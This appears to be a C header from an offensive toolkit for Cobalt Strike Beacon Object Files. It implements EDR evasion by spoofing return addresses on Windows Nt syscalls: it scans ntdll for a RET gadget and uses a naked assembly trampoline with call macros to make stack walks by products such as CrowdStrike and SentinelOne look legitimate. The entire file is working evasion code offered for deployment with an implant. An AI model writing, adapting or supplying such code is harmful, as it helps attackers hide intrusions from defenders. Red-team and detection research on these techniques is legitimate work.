/*
 * spoof.h -- return-address spoofing for Nt syscall stubs (x64 BOF only).
 *
 * Stack-walking EDR drivers (SentinelOne 22.1 SP1+, CrowdStrike Falcon)
 * flag syscalls where any return address falls in unbacked executable
 * memory -- exactly where the COFF loader maps BOF code.  This module
 * inserts an ntdll RET gadget as the visible first return frame so the
 * top of the user-mode stack at syscall time reads:
 *
 *   frame 0: ntdll!NtXxx        (syscall stub -- legitimate)
 *   frame 1: ntdll + offset     (RET gadget   -- legitimate)
 *   frame 2: BOF return address  (unbacked, one frame deeper)
 *
 * This defeats single-frame return-address validation.  For full stack
 * isolation against deep walkers (CrowdStrike HEED / Intel CET shadow
 * stack), compile with -DGATE and deploy under Cobalt Strike 4.10+
 * BeaconGate.
 *
 * SAFE ONLY for direct Nt syscall stubs (which never touch shadow space).
 * Do NOT route kernel32/kernelbase wrapper functions through SCALL.
 *
 * Usage:
 *   #include "spoof.h"           // after all DFR / typedef declarations
 *   init_spoof(any_ntdll_fn);    // once, before the first SCALL
 *   st = SCALL6(pNtFoo, a1, a2, a3, a4, a5, a6);
 */
#ifndef SPOOF_H_
#define SPOOF_H_

/* ------------------------------------------------------------------ */
#if defined(_WIN64) && !defined(TEST)
/* ------------------------------------------------------------------ */

static volatile PVOID g_spoof_gadget = (PVOID)1; /* non-zero init (rule 1) */

/*
 * init_spoof -- scan from a known ntdll function for a RET (0xC3) byte
 * and stash its address in g_spoof_gadget.  Pass any resolved ntdll
 * function pointer the BOF already has (e.g. pNtClose).
 */
static void init_spoof(PVOID ntdll_fn)
{
    unsigned char *p = (unsigned char *)ntdll_fn;
    int i;
    if (!p) return;
    for (i = 0; i < 64; i++) {
        if (p[i] == 0xC3) {
            g_spoof_gadget = (PVOID)(p + i);
            return;
        }
    }
}

/*
 * spoof_syscall -- naked trampoline for return-address spoofing.
 *
 * Receives (up to 12 args total = gadget + target + 10 actual args):
 *   RCX = ntdll RET gadget    RDX = target Nt function
 *   R8  = arg1 for target     R9  = arg2 for target
 *   [RSP+0x28..0x68] = arg3 .. arg10 for target
 *
 * Shifts the two leading parameters out, inserts a spoofed return
 * frame (gadget + real return), and JMPs to the target.
 *
 * Stack at target entry (RSP = caller_RSP - 16):
 *   [RSP+0x00] = gadget        (target's RET lands here -- ntdll addr)
 *   [RSP+0x08] = real return   (gadget's RET lands here -- back to C)
 *   [RSP+0x10..0x20] = shadow  (unused by Nt syscall stubs)
 *   [RSP+0x28+]      = target stack args (a5..a10)
 *
 * After target RET -> gadget RET: RSP restored, control returns to
 * the C caller with NTSTATUS in RAX.
 */
__attribute__((naked, noinline))
static void spoof_syscall(void)
{
    __asm__ volatile (
        ".intel_syntax noprefix         \n"
        "mov  r11, rcx                  \n" /* r11 = gadget               */
        "mov  r10, rdx                  \n" /* r10 = target function      */
        "mov  rax, [rsp]               \n" /* rax = real return address   */
        "mov  rcx, r8                   \n" /* target arg1                */
        "mov  rdx, r9                   \n" /* target arg2                */
        "mov  r8,  [rsp + 0x28]        \n" /* target arg3                */
        "mov  r9,  [rsp + 0x30]        \n" /* target arg4                */
        "sub  rsp, 0x08                \n" /* room for extra RET frame   */
        "mov  [rsp],      r11          \n" /* spoofed return = gadget    */
        "mov  [rsp+0x08], rax          \n" /* hidden return = real addr  */
        /* shift remaining stack args down (a5..a10)                      */
        "mov  r11, [rsp + 0x40]        \n"
        "mov  [rsp + 0x28], r11        \n" /* a5                         */
        "mov  r11, [rsp + 0x48]        \n"
        "mov  [rsp + 0x30], r11        \n" /* a6                         */
        "mov  r11, [rsp + 0x50]        \n"
        "mov  [rsp + 0x38], r11        \n" /* a7                         */
        "mov  r11, [rsp + 0x58]        \n"
        "mov  [rsp + 0x40], r11        \n" /* a8                         */
        "mov  r11, [rsp + 0x60]        \n"
        "mov  [rsp + 0x48], r11        \n" /* a9                         */
        "mov  r11, [rsp + 0x68]        \n"
        "mov  [rsp + 0x50], r11        \n" /* a10                        */
        "mov  r11, [rsp + 0x70]        \n"
        "mov  [rsp + 0x58], r11        \n" /* a11 (benign nop for <11)   */
        "jmp  r10                       \n" /* -> target (no CALL)        */
        ".att_syntax prefix             \n"
    );
}

/* Function-pointer type matching the trampoline's calling convention.
 * 12 parameters: gadget, target, then up to 10 actual args. */
typedef NTSTATUS (*fn_spoof_t)(
    PVOID, PVOID, ULONG_PTR, ULONG_PTR, ULONG_PTR,
    ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR,
    ULONG_PTR, ULONG_PTR, ULONG_PTR);

/* ---- Spoofed-call macros (1..10 target args) --------------------- */

#define SCALL1(fn, a1) \
    (NTSTATUS)((fn_spoof_t)spoof_syscall)( \
        g_spoof_gadget,(PVOID)(fn),(ULONG_PTR)(a1),0,0,0,0,0,0,0,0,0)

#define SCALL2(fn, a1,a2) \
    (NTSTATUS)((fn_spoof_t)spoof_syscall)( \
        g_spoof_gadget,(PVOID)(fn),(ULONG_PTR)(a1),(ULONG_PTR)(a2), \
        0,0,0,0,0,0,0,0)

#define SCALL3(fn, a1,a2,a3) \
    (NTSTATUS)((fn_spoof_t)spoof_syscall)( \
        g_spoof_gadget,(PVOID)(fn),(ULONG_PTR)(a1),(ULONG_PTR)(a2), \
        (ULONG_PTR)(a3),0,0,0,0,0,0,0)

#define SCALL4(fn, a1,a2,a3,a4) \
    (NTSTATUS)((fn_spoof_t)spoof_syscall)( \
        g_spoof_gadget,(PVOID)(fn),(ULONG_PTR)(a1),(ULONG_PTR)(a2), \
        (ULONG_PTR)(a3),(ULONG_PTR)(a4),0,0,0,0,0,0)

#define SCALL5(fn, a1,a2,a3,a4,a5) \
    (NTSTATUS)((fn_spoof_t)spoof_syscall)( \
        g_spoof_gadget,(PVOID)(fn),(ULONG_PTR)(a1),(ULONG_PTR)(a2), \
        (ULONG_PTR)(a3),(ULONG_PTR)(a4),(ULONG_PTR)(a5),0,0,0,0,0)

#define SCALL6(fn, a1,a2,a3,a4,a5,a6) \
    (NTSTATUS)((fn_spoof_t)spoof_syscall)( \
        g_spoof_gadget,(PVOID)(fn),(ULONG_PTR)(a1),(ULONG_PTR)(a2), \
        (ULONG_PTR)(a3),(ULONG_PTR)(a4),(ULONG_PTR)(a5),(ULONG_PTR)(a6), \
        0,0,0,0)

#define SCALL7(fn, a1,a2,a3,a4,a5,a6,a7) \
    (NTSTATUS)((fn_spoof_t)spoof_syscall)( \
        g_spoof_gadget,(PVOID)(fn),(ULONG_PTR)(a1),(ULONG_PTR)(a2), \
        (ULONG_PTR)(a3),(ULONG_PTR)(a4),(ULONG_PTR)(a5),(ULONG_PTR)(a6), \
        (ULONG_PTR)(a7),0,0,0)

#define SCALL8(fn, a1,a2,a3,a4,a5,a6,a7,a8) \
    (NTSTATUS)((fn_spoof_t)spoof_syscall)( \
        g_spoof_gadget,(PVOID)(fn),(ULONG_PTR)(a1),(ULONG_PTR)(a2), \
        (ULONG_PTR)(a3),(ULONG_PTR)(a4),(ULONG_PTR)(a5),(ULONG_PTR)(a6), \
        (ULONG_PTR)(a7),(ULONG_PTR)(a8),0,0)

#define SCALL9(fn, a1,a2,a3,a4,a5,a6,a7,a8,a9) \
    (NTSTATUS)((fn_spoof_t)spoof_syscall)( \
        g_spoof_gadget,(PVOID)(fn),(ULONG_PTR)(a1),(ULONG_PTR)(a2), \
        (ULONG_PTR)(a3),(ULONG_PTR)(a4),(ULONG_PTR)(a5),(ULONG_PTR)(a6), \
        (ULONG_PTR)(a7),(ULONG_PTR)(a8),(ULONG_PTR)(a9),0)

#define SCALL10(fn, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10) \
    (NTSTATUS)((fn_spoof_t)spoof_syscall)( \
        g_spoof_gadget,(PVOID)(fn),(ULONG_PTR)(a1),(ULONG_PTR)(a2), \
        (ULONG_PTR)(a3),(ULONG_PTR)(a4),(ULONG_PTR)(a5),(ULONG_PTR)(a6), \
        (ULONG_PTR)(a7),(ULONG_PTR)(a8),(ULONG_PTR)(a9),(ULONG_PTR)(a10))

/* 13-parameter type for SCALL11 (gadget + target + 11 actual args). */
typedef NTSTATUS (*fn_spoof_13_t)(
    PVOID, PVOID, ULONG_PTR, ULONG_PTR, ULONG_PTR,
    ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR,
    ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR);

#define SCALL11(fn, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10,a11) \
    (NTSTATUS)((fn_spoof_13_t)spoof_syscall)( \
        g_spoof_gadget,(PVOID)(fn),(ULONG_PTR)(a1),(ULONG_PTR)(a2), \
        (ULONG_PTR)(a3),(ULONG_PTR)(a4),(ULONG_PTR)(a5),(ULONG_PTR)(a6), \
        (ULONG_PTR)(a7),(ULONG_PTR)(a8),(ULONG_PTR)(a9),(ULONG_PTR)(a10), \
        (ULONG_PTR)(a11))

/* ------------------------------------------------------------------ */
#else  /* TEST mode or x86: direct calls, no spoofing. */
/* ------------------------------------------------------------------ */

#define init_spoof(p)                                    ((void)0)
#define SCALL1(fn, a1)                                   fn(a1)
#define SCALL2(fn, a1,a2)                                fn(a1,a2)
#define SCALL3(fn, a1,a2,a3)                             fn(a1,a2,a3)
#define SCALL4(fn, a1,a2,a3,a4)                          fn(a1,a2,a3,a4)
#define SCALL5(fn, a1,a2,a3,a4,a5)                       fn(a1,a2,a3,a4,a5)
#define SCALL6(fn, a1,a2,a3,a4,a5,a6)                    fn(a1,a2,a3,a4,a5,a6)
#define SCALL7(fn, a1,a2,a3,a4,a5,a6,a7)                 fn(a1,a2,a3,a4,a5,a6,a7)
#define SCALL8(fn, a1,a2,a3,a4,a5,a6,a7,a8)              fn(a1,a2,a3,a4,a5,a6,a7,a8)
#define SCALL9(fn, a1,a2,a3,a4,a5,a6,a7,a8,a9)           fn(a1,a2,a3,a4,a5,a6,a7,a8,a9)
#define SCALL10(fn, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10)      fn(a1,a2,a3,a4,a5,a6,a7,a8,a9,a10)
#define SCALL11(fn, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10,a11) fn(a1,a2,a3,a4,a5,a6,a7,a8,a9,a10,a11)

/* ------------------------------------------------------------------ */
#endif
/* ------------------------------------------------------------------ */

#endif /* SPOOF_H_ */
